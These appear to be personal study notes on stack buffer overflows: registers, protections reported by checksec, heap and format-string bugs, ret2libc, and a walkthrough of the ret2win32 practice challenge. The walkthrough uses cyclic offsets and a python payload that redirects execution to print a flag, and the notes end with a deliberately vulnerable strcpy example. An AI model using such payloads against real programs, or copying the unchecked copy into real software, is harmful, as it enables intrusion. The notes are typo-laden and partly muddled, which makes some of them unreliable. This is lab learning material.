- note if the address is sigifintly higher then its stack address
note for `lea    eax,[ebp-0x28]`
- check good.py script
## Registers and  Architecture

RDI, RSI, RDX, RCX, R8, R9:
Used to pass the first six function arguments in x86_64 (System V ABI).
RAX:
Used for arithmetic operations and stores function return values.

| 32-bit | 64-bit  | Definition          |
| ------ | ------- | ------------------- |
| ESP    | RSP     | stack pointer       |
| EBP    | **RBP** | base pointer        |
| EIP    | RIP     | Instruction Pointer |

****
A buffer overflow occurs when a program writes more data into a buffer than it can hold,
## Tools
- IDE reverser
- **checksec** `Defence mechanisim` 
	- **Stack: Canary** → A random value places before the return address. 
	  If modified the program terminate`no Stack-based`
	- **NX(`No-execute`) :** → Preventing execution of code on the stack `** no shell ,Ret2Libc or ROP`
	- **PIE:  `ASLR`**  →Allows the binary itself to be loades at random address 
	  ALSR randomizes memory regions(stack,heap ,libc, PIE )
	  `main function and otehrs can't be located `
- **File** `artichrture x64 x86 ,and strip or not`
- gdb-peda [[GDB ,PWndgb]]
- nm ./vuln
## Types of BOF
### **Stack-based BOF** 
 - **Location :** Stack(RAM)
- **The target** : `Saved Return Address (EIP,RIP)`
- **Cause :** Insecure functions (`gets ,strcpy ,sprintf ,scanf`)
- **Goal :** Redirect execution flow 
- **Timing Attack**  `sending a and the uesr=admin if a is right the server will take long time to proccess it then response with false `

- **Heap-Based BOF**
```
Location: Heap
Target: Heap metadata, function pointers, object vtables
More complex than stack-based BOF
Often used for use-after-free or heap grooming attacks
  
  ```
- `A long-term and more dynamic data storage area may also be needed, which is
	called the heap,`
	- Place : `Heap` programmers  tack it 
	- Target : `User Data or object pointers` as no return address available
	- complicated 
- **Format String** 
```
Occurs when user input is passed directly as a format string:
printf(user_input)

Attackers can:
- Read memory using %x / %p
- Write to memory using %n

```
	- passing data to `printf(user_input)` 
	- attacker can `spying on the RAM with %x or %p` or inject arbitrary commands with `%n`

Ex; program is aspect 4 bytes 
- attacker send 12 bytes 
	Buffer (4 bytes)
	Saved EBP (4 bytes)
	Return Address (4 bytes)

ret2*-based attack = NX DF
```
ret2libc:
Used when NX is enabled.
Instead of injecting shellcode, execution is redirected to libc functions
such as system("/bin/sh") or a normal nucalled function

```


## Hacking
- we check teh security mechanisms with `checksec and file`
- we tried to overflow it with `cyclic 100 `
- `cyclic -l laaa` we got 44 wich is the **Offset**
- `dmesg` to prove the over flow as in the pic segmentation fault `segfualt`

![[segfault.png]]
- to get the offset 
```c
pwndbg -q ./ret2win42

gdb-peda$ cyclic 100
		run //send the value

	
```
the EIP is rewrite as `0x6161616c` = laaa
```c
cyclic -l laaa
// OFFSET IS 44
pwndbg> info address pwnme
		# 0x804862c 

```



listing the functions
```c
gdb-peda$ info functions 
All defined functions:

Non-debugging symbols:
0x08048546  main
0x080485ad  pwnme
0x0804862c  ret2win
. . .

gdb-peda$ disassemble pwnme //disas pwnme function varuables 
x/s address //search for push add 
telescope 0x7fffffffe05c //for refrence not in the hacking
gdb-peda$ disassemble ret2win
Dump of assembler code for function ret2win:
   0x0804863a <+14>:	call   0x80483d0 <puts@plt>
   0x0804863f <+19>:	add    esp,0x10
   0x08048642 <+22>:	sub    esp,0xc
   0x08048645 <+25>:	push   0x8048813
   0x0804864a <+30>:	call   0x80483e0 <system@plt>
   0x0804864f <+35>:	add    esp,0x10
   0x08048652 <+38>:	nop
   0x08048653 <+39>:	leave
   0x08048654 <+40>:	ret
End of assembler dump.
gdb-peda$ x/s 0x8048813
	0x8048813:	"/bin/cat flag.txt"
```

- we want to return to `0x804862c` function  to print the flag
		idk `gdb-peda$ p ret2win $1 = {<text variable, no debug info>} 0x804862c <ret2win>`
as its littile indine 
```python
#0x804862c = 0x0804862c 
python -c 'print("A" *44 + "\x2c\x86\x04\x08")'| ./ret2win32 
#unfortunitly python3 aint working like that
python3 -c 'import sys; sys.stdout.buffer.write(b"A" * 44 + b"\x2c\x86\x04\x08")' | ./ret2win32

```



when targting a function to return mechanism  to it if upove it push fun write the addresse `the push is likily in argument`

```c++
#include <stdio.h>
#include <string.h>
int main(int argc, char *argv[])
{
	char buffer[64];
	if (argc < 2)
{
		printf("Error - You must supply at least one argument\n");
		return 1;
}
	strcpy(buffer, argv[1]);
//secure one
//strncpy(buffer, argv[1], sizeof(buffer) - 1);
//buffer[63] = '\0';

	return 0;
}

```

